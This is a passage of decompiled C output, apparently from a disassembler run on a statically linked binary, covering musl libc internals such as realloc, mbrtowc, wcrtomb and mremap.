          *(ulong *)(uVar7 + 0x20) = (uint)*(undefined8 *)(uVar7 + 0x20) & 0xfff | uVar6;
          puVar4 = (undefined1 *)((long)pvVar10 + (uVar6 - 4));
          *puVar4 = 0;
          iVar13 = (((int)uVar6 + -0x14) - (int)lVar9) - (int)param_2;
          if (iVar13 != 0) {
            puVar4[-iVar13] = 0;
            if (iVar13 < 5) {
              cVar16 = (char)iVar13 * ' ';
            }
            else {
              *(int *)(puVar4 + -4) = iVar13;
              cVar16 = -0x60;
              puVar4[-5] = 0;
            }
          }
          *(byte *)((long)pvVar3 + -3) = (*(byte *)((long)pvVar3 + -3) & 0x1f) + cVar16;
          return pvVar3;
        }
      }
    }
    else {
      uVar7 = param_2 + 3 >> 4;
      if (param_2 + 3 < 0xa0) {
        iVar13 = (int)uVar7 + 1;
      }
      else {
        uVar7 = uVar7 + 1;
        uVar17 = (uint)(uVar7 >> 2) & 0x3fffffff | (uint)(uVar7 >> 1) & 0x7fffffff;
        uVar17 = uVar17 | uVar17 >> 2;
        uVar17 = uVar17 | uVar17 >> 4;
        uVar17 = uVar17 | uVar17 >> 8;
        iVar1 = (char)debruijn32_0[(~uVar17 & uVar17 + 1) * 0x76be629 >> 0x1b] * 4;
        iVar13 = iVar1 + -3;
        iVar5 = iVar1 + -4;
        if (*(ushort *)(__malloc_size_classes + (long)(iVar1 + -3) * 2) < uVar7) {
          iVar13 = iVar1 + -1;
          iVar5 = iVar1 + -2;
        }
        if (*(ushort *)(__malloc_size_classes + (long)iVar5 * 2) < uVar7) {
          iVar13 = iVar5 + 2;
        }
      }
      if ((int)(uint)bVar12 <= iVar13) {
        cVar16 = '\0';
        iVar13 = (int)uVar6 - (int)param_2;
        if (iVar13 != 0) {
          pcVar2[-iVar13] = '\0';
          if (iVar13 < 5) {
            cVar16 = (char)iVar13 * ' ';
          }
          else {
            *(int *)(pcVar2 + -4) = iVar13;
            cVar16 = -0x60;
            pcVar2[-5] = '\0';
          }
        }
        *(byte *)((long)param_1 + -3) = (*(byte *)((long)param_1 + -3) & 0x1f) + cVar16;
        return param_1;
      }
    }
    pvVar10 = (void *)__libc_malloc_impl(param_2);
    if (pvVar10 == (void *)0x0) {
      return (void *)0x0;
    }
    uVar15 = (long)(pcVar2 + -uVar15) - (long)param_1;
    if (uVar15 <= param_2) {
      param_2 = uVar15;
    }
    memcpy(pvVar10,param_1,param_2);
    __libc_free(param_1);
    return pvVar10;
  }
  do {
                    /* WARNING: Do nothing block with infinite loop */
  } while( true );
}


// ---------------------------------------------------------
// Function: copysignl @ 00113580
// ---------------------------------------------------------

void copysignl(void)

{
  return;
}


// ---------------------------------------------------------
// Function: scalbnl @ 001135b0
// ---------------------------------------------------------

void scalbnl(void)

{
  return;
}


// ---------------------------------------------------------
// Function: fabsl @ 00113650
// ---------------------------------------------------------

void fabsl(void)

{
  return;
}


// ---------------------------------------------------------
// Function: fmodl @ 00113660
// ---------------------------------------------------------

void fmodl(void)

{
  ushort in_FPUStatusWord;
  
  do {
  } while ((in_FPUStatusWord & 0x400) != 0);
  return;
}


// ---------------------------------------------------------
// Function: mbrtowc @ 00113680
// ---------------------------------------------------------

size_t mbrtowc(wchar_t *__pwc,char *__s,size_t __n,mbstate_t *__p)

{
  byte *pbVar1;
  byte bVar2;
  int *piVar3;
  size_t sVar4;
  wchar_t wVar5;
  mbstate_t *pmVar6;
  wchar_t *pwVar7;
  long *in_FS_OFFSET;
  wchar_t local_14;
  long local_10;
  
  local_10 = in_FS_OFFSET[5];
  pmVar6 = (mbstate_t *)&internal_state_0;
  if (__p != (mbstate_t *)0x0) {
    pmVar6 = __p;
  }
  wVar5 = pmVar6->__count;
  if (__s == (char *)0x0) {
    sVar4 = 0;
    if (wVar5 == L'\0') goto LAB_00113708;
  }
  else {
    pwVar7 = &local_14;
    if (__pwc != (wchar_t *)0x0) {
      pwVar7 = __pwc;
    }
    if (__n == 0) {
LAB_001137a2:
      sVar4 = 0xfffffffffffffffe;
      goto LAB_00113708;
    }
    sVar4 = __n;
    if (wVar5 == L'\0') {
      bVar2 = *__s;
      wVar5 = (wchar_t)bVar2;
      if (-1 < (char)bVar2) {
        *pwVar7 = wVar5;
        sVar4 = (size_t)(wVar5 != L'\0');
        goto LAB_00113708;
      }
      if (**(long **)(*in_FS_OFFSET + 0xa8) == 0) {
        sVar4 = 1;
        *pwVar7 = (int)(char)bVar2 & 0xdfff;
        goto LAB_00113708;
      }
      if (0x32 < (uint)(wVar5 + L'\xffffff3e')) goto LAB_001136ef;
      wVar5 = *(wchar_t *)(__fsmu8 + (ulong)(uint)(wVar5 + L'\xffffff3e') * 4);
      if (__n - 1 == 0) {
LAB_0011379f:
        pmVar6->__count = wVar5;
        goto LAB_001137a2;
      }
      __s = __s + 1;
      sVar4 = __n - 1;
    }
    if ((uint)(((byte)*__s >> 3) - 0x10 | (wVar5 >> 0x1a) + (uint)((byte)*__s >> 3)) < 8) {
      do {
        sVar4 = sVar4 - 1;
        wVar5 = wVar5 << 6 | (byte)*__s - 0x80;
        if (L'\xffffffff' < wVar5) {
          pmVar6->__count = 0;
          sVar4 = __n - sVar4;
          *pwVar7 = wVar5;
          goto LAB_00113708;
        }
        if (sVar4 == 0) goto LAB_0011379f;
        pbVar1 = (byte *)__s + 1;
        __s = (char *)((byte *)__s + 1);
      } while (*pbVar1 - 0x80 < 0x40);
    }
  }
LAB_001136ef:
  pmVar6->__count = 0;
  piVar3 = __errno_location();
  *piVar3 = 0x54;
  sVar4 = 0xffffffffffffffff;
LAB_00113708:
  if (local_10 != in_FS_OFFSET[5]) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return sVar4;
}


// ---------------------------------------------------------
// Function: mbsinit @ 00113800
// ---------------------------------------------------------

int mbsinit(mbstate_t *__ps)

{
  uint uVar1;
  
  uVar1 = 1;
  if (__ps != (mbstate_t *)0x0) {
    uVar1 = (uint)(__ps->__count == 0);
  }
  return uVar1;
}


// ---------------------------------------------------------
// Function: wcrtomb @ 00113820
// ---------------------------------------------------------

size_t wcrtomb(char *__s,wchar_t __wc,mbstate_t *__ps)

{
  byte bVar1;
  int *piVar2;
  byte bVar3;
  long *in_FS_OFFSET;
  
  if (__s == (char *)0x0) {
    return 1;
  }
  bVar3 = (byte)__wc;
  if ((uint)__wc < 0x80) {
    *__s = bVar3;
    return 1;
  }
  if (**(long **)(*in_FS_OFFSET + 0xa8) == 0) {
    if ((uint)(__wc + L'\xffff2080') < 0x80) {
      *__s = bVar3;
      return 1;
    }
  }
  else {
    bVar1 = (byte)(__wc >> 6);
    if ((uint)__wc < 0x800) {
      __s[1] = bVar3 & 0x3f | 0x80;
      *__s = bVar1 | 0xc0;
      return 2;
    }
    if (((uint)(__wc + L'\xffff2000') < 0x2000) || ((uint)__wc < 0xd800)) {
      *__s = (byte)(__wc >> 0xc) | 0xe0;
      __s[2] = bVar3 & 0x3f | 0x80;
      __s[1] = bVar1 & 0x3f | 0x80;
      return 3;
    }
    if ((uint)(__wc + L'\xffff0000') < 0x100000) {
      *(wchar_t *)__s =
           (((__wc & 0x3fU) << 8 | __wc >> 6 & 0x3fU) << 8 | __wc >> 0xc & 0x3fU) << 8 |
           __wc >> 0x12 & 0xffU | DAT_0011549c;
      return 4;
    }
  }
  piVar2 = __errno_location();
  *piVar2 = 0x54;
  return 0xffffffffffffffff;
}


// ---------------------------------------------------------
// Function: close_file @ 00113960
// ---------------------------------------------------------

void close_file(long param_1)

{
  if (param_1 == 0) {
    return;
  }
  if (-1 < *(int *)(param_1 + 0x8c)) {
    __lockfile();
  }
  if (*(long *)(param_1 + 0x28) != *(long *)(param_1 + 0x38)) {
    (**(code **)(param_1 + 0x48))(param_1,0,0);
  }
  if (*(long *)(param_1 + 8) != *(long *)(param_1 + 0x10)) {
                    /* WARNING: Could not recover jumptable at 0x001139a4. Too many branches */
                    /* WARNING: Treating indirect jump as call */
    (**(code **)(param_1 + 0x50))(param_1,*(long *)(param_1 + 8) - *(long *)(param_1 + 0x10),1);
    return;
  }
  return;
}


// ---------------------------------------------------------
// Function: __stdio_exit_needed @ 001139d0
// ---------------------------------------------------------

void __stdio_exit_needed(void)

{
  long lVar1;
  long *plVar2;
  
  plVar2 = (long *)__ofl_lock();
  for (lVar1 = *plVar2; lVar1 != 0; lVar1 = *(long *)(lVar1 + 0x70)) {
    close_file(lVar1);
  }
  close_file(dummy_file);
  close_file(dummy);
  close_file(dummy);
  return;
}


// ---------------------------------------------------------
// Function: clock_nanosleep @ 00113a20
// ---------------------------------------------------------

int clock_nanosleep(clockid_t __clock_id,int __flags,timespec *__req,timespec *__rem)

{
  int iVar1;
  
  if (__clock_id == 3) {
    return 0x16;
  }
  if (__clock_id != 0 || __flags != 0) {
    iVar1 = __syscall_cp(0xe6,(long)__clock_id,(long)__flags,__req,__rem,0,0);
    return -iVar1;
  }
  iVar1 = __syscall_cp(0x23,__req,__rem,0,0,0,0);
  return -iVar1;
}


// ---------------------------------------------------------
// Function: __libc_realloc @ 00113aa0
// ---------------------------------------------------------

void * __libc_realloc(void *param_1,ulong param_2)

{
  int iVar1;
  char *pcVar2;
  void *pvVar3;
  undefined1 *puVar4;
  int iVar5;
  ulong uVar6;
  ulong uVar7;
  int *piVar8;
  long lVar9;
  void *pvVar10;
  long lVar11;
  byte bVar12;
  int iVar13;
  byte bVar14;
  ulong uVar15;
  char cVar16;
  uint uVar17;
  ulong uVar18;
  uint uVar19;
  
  if (param_1 == (void *)0x0) {
    pvVar10 = (void *)__libc_malloc_impl(param_2);
    return pvVar10;
  }
  if (0x7fffffffffffeffe < param_2) {
    piVar8 = __errno_location();
    *piVar8 = 0xc;
    return (void *)0x0;
  }
  if (((ulong)param_1 & 0xf) != 0) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  uVar15 = (ulong)*(ushort *)((long)param_1 + -2);
  uVar17 = *(byte *)((long)param_1 + -3) & 0x1f;
  uVar19 = *(byte *)((long)param_1 + -3) & 0x1f;
  if (*(char *)((long)param_1 + -4) != '\0') {
    if (*(ushort *)((long)param_1 + -2) != 0) {
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
    uVar15 = (ulong)*(int *)((long)param_1 + -8);
    if (*(int *)((long)param_1 + -8) < 0x10000) {
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
  }
  iVar13 = (int)uVar15;
  uVar7 = *(ulong *)((long)param_1 + (-0x10 - (long)(iVar13 << 4)));
  if ((long)param_1 + (-0x10 - (long)(iVar13 << 4)) != *(long *)(uVar7 + 0x10)) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  if ((*(byte *)(uVar7 + 0x20) & 0x1f) < uVar19) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  if ((*(uint *)(uVar7 + 0x18) >> uVar17 & 1) != 0) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  if ((*(uint *)(uVar7 + 0x1c) >> uVar17 & 1) != 0) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  if (*(long *)(uVar7 & 0xfffffffffffff000) != __malloc_context) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  uVar17 = *(ushort *)(uVar7 + 0x20) >> 6 & 0x3f;
  if ((byte)uVar17 < 0x30) {
    if (iVar13 < (int)(uVar19 * *(ushort *)(__malloc_size_classes + (ulong)uVar17 * 2))) {
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
    if ((int)((uVar19 + 1) * (uint)*(ushort *)(__malloc_size_classes + (ulong)uVar17 * 2)) <= iVar13
       ) {
LAB_00113b99:
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
    if (*(ulong *)(uVar7 + 0x20) < 0x1000) goto LAB_00113c10;
LAB_00113ba4:
    uVar6 = *(ulong *)(uVar7 + 0x20) & 0xfffffffffffff000;
    if ((uVar6 >> 4) - 1 < uVar15) {
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
    bVar12 = *(byte *)((long)param_1 + -3);
    bVar14 = bVar12 & 0x1f;
    if ((*(byte *)(uVar7 + 0x20) & 0x1f) == 0) {
      lVar11 = uVar6 - 0x10;
      goto LAB_00113c35;
    }
  }
  else {
    if ((~*(ushort *)(uVar7 + 0x20) & 0xfc0) != 0) goto LAB_00113b99;
    if (0xfff < *(ulong *)(uVar7 + 0x20)) goto LAB_00113ba4;
LAB_00113c10:
    bVar12 = *(byte *)((long)param_1 + -3);
    bVar14 = bVar12 & 0x1f;
  }
  lVar11 = (long)(int)((uint)*(ushort *)
                              (__malloc_size_classes +
                              (ulong)(*(ushort *)(uVar7 + 0x20) >> 6 & 0x3f) * 2) << 4);
LAB_00113c35:
  lVar9 = *(long *)(uVar7 + 0x10) + 0x10 + (ulong)bVar14 * lVar11;
  pcVar2 = (char *)(lVar9 + -4 + lVar11);
  if (bVar12 < 0xa0) {
    uVar15 = (ulong)(bVar12 >> 5);
  }
  else {
    if (bVar12 >> 5 != 5) {
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
    uVar15 = (ulong)*(uint *)(pcVar2 + -4);
    if (uVar15 < 5) {
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
    if (pcVar2[-5] != '\0') {
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
  }
  uVar6 = (long)pcVar2 - (long)param_1;
  if (uVar6 < uVar15) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  if (pcVar2[-uVar15] == '\0') {
    if (*pcVar2 != '\0') {
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
    bVar12 = (byte)(*(ushort *)(uVar7 + 0x20) >> 6) & 0x3f;
    uVar18 = 0x1ffeb;
    if (uVar6 < 0x1ffec) {
      uVar18 = uVar6;
    }
    if (uVar18 < param_2) {
      if ((0x1ffeb < param_2) && (0x2f < bVar12)) {
        if ((~*(ushort *)(uVar7 + 0x20) & 0xfc0) != 0) {
          do {
                    /* WARNING: Do nothing block with infinite loop */
          } while( true );
        }
        pvVar10 = *(void **)(uVar7 + 0x10);
        lVar9 = (long)param_1 - lVar9;
        uVar18 = *(ulong *)(uVar7 + 0x20) & 0xfffffffffffff000;
        uVar6 = lVar9 + 0x1013 + param_2 & 0xfffffffffffff000;
        if (uVar18 != uVar6) {
          pvVar10 = mremap(pvVar10,uVar18,uVar6,1);
        }
        if (pvVar10 != (void *)0xffffffffffffffff) {
          *(void **)(uVar7 + 0x10) = pvVar10;
          pvVar3 = (void *)((long)pvVar10 + lVar9 + 0x10);
          cVar16 = '\0';
          *(ulong *)(uVar7 + 0x20) = (uint)*(undefined8 *)(uVar7 + 0x20) & 0xfff | uVar6;
          puVar4 = (undefined1 *)((long)pvVar10 + (uVar6 - 4));
          *puVar4 = 0;
          iVar13 = (((int)uVar6 + -0x14) - (int)lVar9) - (int)param_2;
          if (iVar13 != 0) {
            puVar4[-iVar13] = 0;
            if (iVar13 < 5) {
              cVar16 = (char)iVar13 * ' ';
            }
            else {
              *(int *)(puVar4 + -4) = iVar13;
              cVar16 = -0x60;
              puVar4[-5] = 0;
            }
          }
          *(byte *)((long)pvVar3 + -3) = (*(byte *)((long)pvVar3 + -3) & 0x1f) + cVar16;
          return pvVar3;
        }
      }
    }
    else {
      uVar7 = param_2 + 3 >> 4;
      if (param_2 + 3 < 0xa0) {
        iVar13 = (int)uVar7 + 1;
      }
      else {
        uVar7 = uVar7 + 1;
        uVar17 = (uint)(uVar7 >> 2) & 0x3fffffff | (uint)(uVar7 >> 1) & 0x7fffffff;
        uVar17 = uVar17 | uVar17 >> 2;
        uVar17 = uVar17 | uVar17 >> 4;
        uVar17 = uVar17 | uVar17 >> 8;
        iVar1 = (char)debruijn32_0[(~uVar17 & uVar17 + 1) * 0x76be629 >> 0x1b] * 4;
        iVar13 = iVar1 + -3;
        iVar5 = iVar1 + -4;
        if (*(ushort *)(__malloc_size_classes + (long)(iVar1 + -3) * 2) < uVar7) {
          iVar13 = iVar1 + -1;
          iVar5 = iVar1 + -2;
        }
        if (*(ushort *)(__malloc_size_classes + (long)iVar5 * 2) < uVar7) {
          iVar13 = iVar5 + 2;
        }
      }
      if ((int)(uint)bVar12 <= iVar13) {
        cVar16 = '\0';
        iVar13 = (int)uVar6 - (int)param_2;
        if (iVar13 != 0) {
          pcVar2[-iVar13] = '\0';
          if (iVar13 < 5) {
            cVar16 = (char)iVar13 * ' ';
          }
          else {
            *(int *)(pcVar2 + -4) = iVar13;
            cVar16 = -0x60;
            pcVar2[-5] = '\0';
          }
        }
        *(byte *)((long)param_1 + -3) = (*(byte *)((long)param_1 + -3) & 0x1f) + cVar16;
        return param_1;
      }
    }
    pvVar10 = (void *)__libc_malloc_impl(param_2);
    if (pvVar10 == (void *)0x0) {
      return (void *)0x0;
    }
    uVar15 = (long)(pcVar2 + -uVar15) - (long)param_1;
    if (uVar15 <= param_2) {
      param_2 = uVar15;
    }
    memcpy(pvVar10,param_1,param_2);
    __libc_free(param_1);
    return pvVar10;
  }
  do {
                    /* WARNING: Do nothing block with infinite loop */
  } while( true );
}


// ---------------------------------------------------------
// Function: dummy @ 00113f60
// ---------------------------------------------------------

void dummy(void)

{
  return;
}


// ---------------------------------------------------------
// Function: mremap @ 00113f70
// ---------------------------------------------------------

void * mremap(void *__addr,size_t __old_len,size_t __new_len,int __flags,...)

{
  long lVar1;
  void *pvVar2;
  int *piVar3;
  undefined8 in_R8;
  undefined8 uVar4;
  long in_FS_OFFSET;
  
  lVar1 = *(long *)(in_FS_OFFSET + 0x28);
  if (__new_len < 0x7fffffffffffffff) {
    uVar4 = 0;
    if ((___flags & 2) != 0) {
      __vm_wait();
      ___flags = ___flags & 0xffffffff;
      uVar4 = in_R8;
    }
    syscall();
    pvVar2 = (void *)__syscall_ret(0x19,__old_len,__new_len,___flags,uVar4);
  }
  else {
    piVar3 = __errno_location();
    *piVar3 = 0xc;
    pvVar2 = (void *)0xffffffffffffffff;
  }
  if (lVar1 == *(long *)(in_FS_OFFSET + 0x28)) {
    return pvVar2;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: _DT_FINI @ 00114039
// ---------------------------------------------------------

undefined8 _DT_FINI(void)

{
  undefined8 in_RAX;
  
  return in_RAX;
}


